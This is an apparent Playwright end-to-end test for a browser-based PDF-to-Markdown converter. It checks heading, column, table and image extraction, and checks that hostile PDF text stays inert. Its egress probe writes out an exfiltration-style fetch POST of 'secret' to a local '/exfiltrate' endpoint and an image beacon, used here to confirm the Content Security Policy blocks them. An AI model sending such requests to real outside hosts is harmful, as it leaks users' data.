// Drives the real page in Chromium: picks a file the way a user would, then
// checks what the app put on screen.
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { readFile } from "node:fs/promises";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { chromium } from "playwright";
import { serve } from "./serve.mjs";
import { build, HOSTILE } from "./make-fixtures.mjs";

const here = dirname(fileURLToPath(import.meta.url));
const root = resolve(here, "..");

export async function runE2E() {
  const fixture = await build();
  const host = await serve(root);
  const browser = await chromium.launch();
  const page = await browser.newPage();
  const problems = [];
  page.on("pageerror", (e) => problems.push(`pageerror: ${e.message}`));
  page.on("console", (m) => {
    if (m.type() === "error") problems.push(`console: ${m.text()}`);
  });

  let failed = 0;
  const check = (name, fn) => {
    try {
      fn();
      console.log(`  ok   ${name}`);
    } catch (err) {
      failed++;
      console.log(`  FAIL ${name}\n       ${err.message}`);
    }
  };

  try {
    await page.goto(`http://127.0.0.1:${host.port}/index.html`);
    await page.waitForFunction(() => Boolean(globalThis.litedoc));

    await page.setInputFiles("#file", fixture);
    await page.waitForSelector("#result:not([hidden])", { timeout: 60000 });

    const markdown = await page.textContent("#preview");
    const stats = await page.evaluate(() => ({
      ...globalThis.litedoc.last.stats,
      imageNames: [...globalThis.litedoc.last.images.keys()],
    }));
    console.log("\n----- markdown -----\n" + markdown + "\n--------------------\n");

    check("title becomes an H1", () => {
      assert.match(markdown, /^# Deep Structural Neural Mapping$/m);
    });
    check("subtitle becomes a deeper heading", () => {
      assert.match(markdown, /^#{2,3} A study in layout-aware extraction$/m);
    });
    check("paragraph lines are rejoined", () => {
      assert.match(markdown, /unstructured inputs directly/);
    });
    check("separate paragraphs stay separate", () => {
      assert.match(markdown, /before it reasons about text\.\n\nA second paragraph/);
    });
    check("running header is stripped", () => {
      assert.doesNotMatch(markdown, /Confidential Draft/);
    });
    check("page numbers are stripped", () => {
      assert.doesNotMatch(markdown, /^Page \d+$/m);
    });
    check("page markers are present and do not outrank headings", () => {
      assert.match(markdown, /^<!-- page 2 -->$/m);
      assert.doesNotMatch(markdown, /^#+ Page \d+$/m);
    });
    check("columns are not interleaved", () => {
      const left = markdown.lastIndexOf("LEFTCOL 12:");
      const right = markdown.indexOf("RIGHTCOL 1:");
      assert.ok(left > 0 && right > 0, "column text missing");
      assert.ok(left < right, "columns were interleaved");
    });
    check("a two-column page is not turned into a table", () => {
      assert.doesNotMatch(markdown, /\|.*LEFTCOL/);
    });
    check("embedded image is extracted and linked", () => {
      assert.match(markdown, /!\[\]\(images\/page-2-\d+\.webp\)/);
      assert.ok(stats.imageNames.some((n) => /^images\/page-2-/.test(n)), "no image asset");
    });
    check("table is reconstructed as a GFM grid", () => {
      assert.match(markdown, /\| Model \| Dataset \| Accuracy \| Params \|/);
      assert.match(markdown, /\| Baseline \| CIFAR-10 \| 72\.1% \| 11M \|/);
      assert.match(markdown, /\| Ours\+aug \| ImageNet \| 76\.8% \| 9M \|/);
    });
    check("bullets become list items", () => {
      assert.match(markdown, /^- The first observation about the table above\.$/m);
    });
    check("no page needed rasterising", () => {
      assert.equal(stats.rasterisedPages, 0);
    });
    check("token stats are reported", () => {
      assert.ok(stats.markdownTokens > 0);
      assert.equal(stats.pdfVisionTokens, 4 * 850);
    });
    check("hostile PDF text is carried as text, never as markup", () => {
      assert.ok(markdown.includes(HOSTILE), "hostile text was altered or dropped");
    });

    const zip = await downloadZip(page);
    check("zip contains document.md and the image folder", () => {
      assert.ok(zip.includes("document.md"), "document.md missing from zip");
      assert.ok(zip.some((n) => n.startsWith("images/")), "images/ missing from zip");
    });
    const inert = await page.evaluate(() => ({
      children: document.getElementById("preview").children.length,
      images: document.images.length,
    }));
    check("the preview renders no elements from PDF content", () => {
      assert.equal(inert.children, 0);
      assert.equal(inert.images, 0);
    });

    // Snapshot before the egress probe, whose whole point is to trip the CSP.
    const errorsDuringConversion = [...problems];
    check("page raised no errors", () => {
      assert.deepEqual(errorsDuringConversion, []);
    });

    const egress = await probeEgress(page);
    check("the page cannot reach an off-origin server", () => {
      assert.equal(egress.hits, 0, "the page reached an off-origin server");
      assert.equal(egress.fetchBlocked, true, "fetch was not blocked");
      const violations = problems.slice(errorsDuringConversion.length).join("\n");
      assert.match(violations, /Content Security Policy/,
        "expected the CSP to be what refused the request");
    });
  } finally {
    await browser.close();
    await host.close();
  }
  return failed;
}

/**
 * Stands up a server on a second port and checks the page cannot talk to it.
 * A different port is a different origin, so this exercises the CSP itself
 * rather than whatever the sandbox happens to allow out.
 */
async function probeEgress(page) {
  let hits = 0;
  const listener = createServer((_req, res) => { hits++; res.end("ok"); });
  await new Promise((ok) => listener.listen(0, "127.0.0.1", ok));
  const port = listener.address().port;
  try {
    const fetchBlocked = await page.evaluate(async (p) => {
      const url = `http://127.0.0.1:${p}/exfiltrate`;
      let blocked = false;
      try {
        await fetch(url, { method: "POST", body: "secret" });
      } catch {
        blocked = true;
      }
      await new Promise((done) => {
        const img = new Image();
        img.onload = img.onerror = done;
        img.src = url;
        setTimeout(done, 1500);
      });
      return blocked;
    }, port);
    await new Promise((r) => setTimeout(r, 300));
    return { hits, fetchBlocked };
  } finally {
    await new Promise((done) => listener.close(done));
  }
}

async function downloadZip(page) {
  const [download] = await Promise.all([
    page.waitForEvent("download"),
    page.click("#download-zip"),
  ]);
  const path = await download.path();
  const buf = await readFile(path);
  return listZipEntries(buf);
}

/** Read the central directory of a ZIP without pulling in a dependency. */
function listZipEntries(buf) {
  const names = [];
  const SIG = 0x02014b50;
  for (let i = 0; i < buf.length - 46; i++) {
    if (buf.readUInt32LE(i) !== SIG) continue;
    const nameLen = buf.readUInt16LE(i + 28);
    names.push(buf.toString("utf8", i + 46, i + 46 + nameLen));
  }
  return names;
}

if (import.meta.url === `file://${process.argv[1]}`) {
  runE2E().then((f) => process.exit(f ? 1 : 0));
}
